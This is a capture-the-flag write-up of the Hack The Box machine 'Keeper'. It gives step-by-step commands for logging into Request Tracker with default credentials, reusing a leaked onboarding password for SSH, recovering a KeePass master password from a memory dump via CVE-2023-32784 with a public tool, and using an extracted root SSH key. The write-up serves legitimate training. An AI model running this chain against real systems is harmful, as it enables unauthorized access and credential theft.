# HTB: Keeper

**Difficulty:** Easy
**OS:** Linux (Ubuntu 22.04.3 LTS)
**IP:** 10.129.144.14
**Domain:** keeper.htb / tickets.keeper.htb

## Synopsis

Keeper is an easy-rated Linux machine, but the path is a genuinely
interesting chain of credential reuse and password-manager forensics
rather than a simple exploit-and-done box. A Request Tracker (RT)
ticketing system uses its well-known, documented default login, which
exposes an admin panel. From there, a careless "initial password"
comment left on a user account leaks a real Unix password through
simple credential reuse. That user's home directory contains a
KeePass database export alongside a full process memory dump — which
together allow recovering the KeePass master password using
**CVE-2023-32784**, a 2023 vulnerability in how KeePass's custom
password textbox leaks characters into process memory. Inside the
recovered database sits a PuTTY-format SSH private key for root,
completing the chain.

## Recon

### Nmap

```bash
nmap -sV -sC 10.129.144.14 -oA recon/nmap/quick
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
```

Only two ports open, and the HTTP response has no title — a thin
surface, and a strong signal that the only way in is through whatever
the web server is actually hosting.

### Finding the real vhost

```bash
curl -si http://10.129.144.14/
```

```html
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Content-Type: text/html

<html>
  <body>
    <a href="http://tickets.keeper.htb/rt/">To raise an IT support ticket, please visit tickets.keeper.htb/rt/</a>
  </body>
</html>
```

The root page itself does nothing except point to a subdomain. Added
it to `/etc/hosts`:

```bash
echo "10.129.144.14 tickets.keeper.htb" | sudo tee -a /etc/hosts
```

Visiting `http://tickets.keeper.htb/rt/` redirects to
`/rt/NoAuth/Login.html` — a login page for **Request Tracker (RT)**,
version `4.4.4+dfsg-2ubuntu1` (visible in the page footer).

## Foothold: RT's documented default credentials

Request Tracker is a specific, well-known open-source ticketing
product — not a custom app — so the right move here is to look up
what credentials *the software itself* ships with by default, rather
than guessing generic pairs like `admin`/`admin` (which fails).

RT's documented out-of-the-box superuser account is:

```
Username: root
Password: password
```

Logging in with this immediately grants full RT admin access.

## Privilege leak via admin comments

As an RT admin, the user list and user-edit pages are browsable
(`Admin → Users`). Opening the profile for **Lise Nørgaard**
(RT username `lnorgaard`, with a **Unix login** field also set to
`lnorgaard` — meaning this account maps to a real system user, not
just an RT-internal one) reveals an admin comment left when the
account was created:

```
New user. Initial password set to Welcome2023!
```

This is a classic credential-reuse trap: an onboarding note meant for
internal reference, readable by anyone with admin access to the
ticketing panel, describing a password for an account that also has
real shell access on the box.

### SSH as lnorgaard

```bash
ssh lnorgaard@10.129.144.14
```

Password: `Welcome2023!`

Login succeeds.

```bash
lnorgaard@keeper:~$ ls
RT30000.zip  user.txt
lnorgaard@keeper:~$ cat user.txt
<user flag>
```

`user.txt` captured immediately. There's also a `RT30000.zip` sitting
in the home directory — clearly named after an RT ticket number,
suggesting she downloaded an attachment from a ticket she was handling
and forgot to clean it up.

```bash
unzip RT30000.zip -d RT30000
cd RT30000
ls
```

```
KeePassDumpFull.dmp  passcodes.kdbx
```

Two files: a KeePass database (`passcodes.kdbx`), and a full process
memory dump (`KeePassDumpFull.dmp`) — almost certainly captured from
the KeePass process while the database was open and in active use.

## CVE-2023-32784: recovering the KeePass master password from memory

### Background

KeePass 2.x (prior to 2.54) uses a custom-developed textbox control,
`SecureTextBoxEx`, for entering the master password — meant to avoid
leaving the password in normal memory the way a standard textbox
would. The vulnerability: for every character typed into this
control, .NET's internal string handling creates a leftover string
fragment in process memory that is effectively impossible to clear.
For example, typing "Password" leaves fragments like `•a`, `••s`,
`•••s`, `••••w`, `•••••o`, `••••••r`, `•••••••d` scattered through
memory — each fragment revealing one character at a specific position
in the password, with earlier characters masked by bullet characters.
A tool that scans a memory dump for this pattern can reconstruct
almost the entire password — every character is recoverable **except
the very first one**, which never gets a clean enough fragment to
identify.

This was assigned **CVE-2023-32784**, fixed in KeePass 2.54. It
doesn't matter whether the memory comes from a live process dump, a
pagefile, a hibernation file, or a full RAM dump — and it works even
if the KeePass workspace was locked, or the process is no longer
running.

### Pulling the dump and running the recovery tool

Transferred both files back to the attacking machine:

```bash
scp lnorgaard@10.129.144.14:~/RT30000/KeePassDumpFull.dmp .
scp lnorgaard@10.129.144.14:~/RT30000/passcodes.kdbx .
```

Used the original PoC tool:
`github.com/vdohney/keepass-password-dumper` (a .NET console app).

```bash
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
```

> **Gotcha #1:** The project targets `net7.0` in its `.csproj`, but the
> installed SDK was `6.0.400`. Rather than installing a whole new SDK,
> retargeted the project to the SDK already available:
> ```bash
> sed -i 's/net7.0/net6.0/' keepass_password_dumper.csproj
> ```

```bash
dotnet run KeePassDumpFull.dmp
```

This prints every recoverable character fragment found in the dump,
then a final summary:

```
Password candidates (character positions):
Unknown characters are displayed as "●"
Combined: ●{,, l, `, -, ', ], A, I, :, =, _, c, M}dgr●d med fl●de
```

### Reconstructing the password

Stripping the noisy candidate list at position 2 and laying out the
cleanly recovered characters by position:

```
1: ?          9: m
2: ? (noisy) 10: e
3: d         11: d
4: g         12: (space)
5: r         13: f
6: ? (noisy) 14: l
7: d         15: ? (noisy)
8: (space)   16: d
9: m         17: e
```

Skeleton: `? ? d g r ? d  m e d  f l ? d e`

The three unresolved positions (1, 2/6, 15) line up with where a
**non-ASCII character** would be — the PoC tool's matching regex is
hardcoded to printable ASCII only (`^[\x20-\x7E]+$`), so it can't
recover characters outside that range, which is a documented
limitation of the tool for non-English passwords.

The RT user profile earlier showed **Language: Danish** for
Lise Nørgaard. Putting that together with the skeleton points to a
well-known Danish phrase — **"rødgrød med fløde"** (a red berry
compote with cream, famous as a tongue-twister foreigners can't
pronounce). Every solid recovered character lines up exactly with
this phrase, and the three gaps are precisely where the Danish letter
`ø` appears:

```
r ø d g r ø d   m e d   f l ø d e
```

### Unlocking the database

```bash
keepassxc-cli open passcodes.kdbx
```

Password: `rødgrød med fløde`

Unlocks successfully, dropping into an interactive shell
(`passcodes.kdbx>`).

```bash
passcodes.kdbx> ls -R
```

```
General/        [empty]
Windows/        [empty]
Network/
  keeper.htb (Ticketing Server)
  Ticketing System
Internet/       [empty]
eMail/          [empty]
Homebanking/    [empty]
Recycle Bin/
  Sample Entry
  Sample Entry #2
```

`Ticketing System` just restates lnorgaard's already-known RT password
— but `keeper.htb (Ticketing Server)` is new.

> **Gotcha #2:** `show -s "Network/keeper.htb (Ticketing Server)"`
> initially failed with "could not find entry" — the parentheses in
> the name were tripping up the shell's path parsing. Used `search`
> first to get the tool's own canonical path string:
> ```bash
> search "Ticketing Server"
> # → /Network/keeper.htb (Ticketing Server)
> show -s "/Network/keeper.htb (Ticketing Server)"
> ```

```
Title: keeper.htb (Ticketing Server)
UserName: root
Password: <redacted>
Notes: PuTTY-User-Key-File-3: ssh-rsa
       Encryption: none
       Comment: rsa-key-20230519
       Public-Lines: 6
       <base64 public key>
       Private-Lines: 14
       <base64 private key>
       Private-MAC: <mac>
```

A full **PuTTY-format SSH private key** for `root`, stored directly in
the Notes field.

## Root

The listed password alone didn't authenticate root directly over SSH
or `su` — it's most likely metadata/a key passphrase rather than
root's actual shell password. The private key is the real path in.

Reconstructed the key into a proper `.ppk` file from the `show`
output:

```bash
cat > root_key.ppk << 'EOF'
PuTTY-User-Key-File-3: ssh-rsa
Encryption: none
Comment: rsa-key-20230519
Public-Lines: 6
<...public key lines...>
Private-Lines: 14
<...private key lines...>
Private-MAC: <mac>
EOF
```

Converted it to OpenSSH format with `puttygen`:

```bash
sudo apt install putty-tools -y
puttygen root_key.ppk -O private-openssh -o root_key.pem
chmod 600 root_key.pem
```

```bash
ssh -i root_key.pem root@10.129.144.14
```

```
root@keeper:~# cat /root/root.txt
<root flag>
```

Root achieved.

## Summary of the chain

1. Nginx root page points to an RT ticketing vhost (`tickets.keeper.htb`)
2. RT's documented default superuser (`root` / `password`) grants admin access
3. Browsing RT's user admin pages leaks a plaintext onboarding password via an admin comment
4. That password is reused for the matching Unix account → SSH login → `user.txt`
5. A leftover ticket attachment (`RT30000.zip`) contains a KeePass database + a KeePass process memory dump
6. **CVE-2023-32784** recovers almost the entire KeePass master password from the memory dump — except characters outside printable ASCII
7. The missing characters map to the Danish letter `ø`; cross-referencing the user's profile language identifies the full password as a well-known Danish phrase
8. Inside the unlocked database: a PuTTY-format SSH private key for `root`
9. Converting the key to OpenSSH format (`puttygen`) and using it for SSH → `root.txt`

## Lessons learned

- Well-known software (ticketing systems, password managers, CMSs)
  often has documented default credentials distinct from generic
  web-admin guesses — checking the product's own docs beats brute
  guessing `admin`/`admin`.
- Admin panels that expose "internal" notes (onboarding comments,
  tickets, change logs) are a common and underrated leak vector for
  real credentials, especially when the same password gets reused
  between a web account and a system account.
- A memory-forensics vulnerability like CVE-2023-32784 isn't just
  theoretical — leftover process dumps or crash dumps casually kept
  around (here, zipped into a ticket attachment) can fully compromise
  a password manager's master password.
- When a recovery tool has known encoding limitations (ASCII-only
  regex), gaps in the recovered output are themselves a clue — cross
  referencing available metadata (a user's stated language, locale,
  name) can fill in exactly what the tool couldn't.
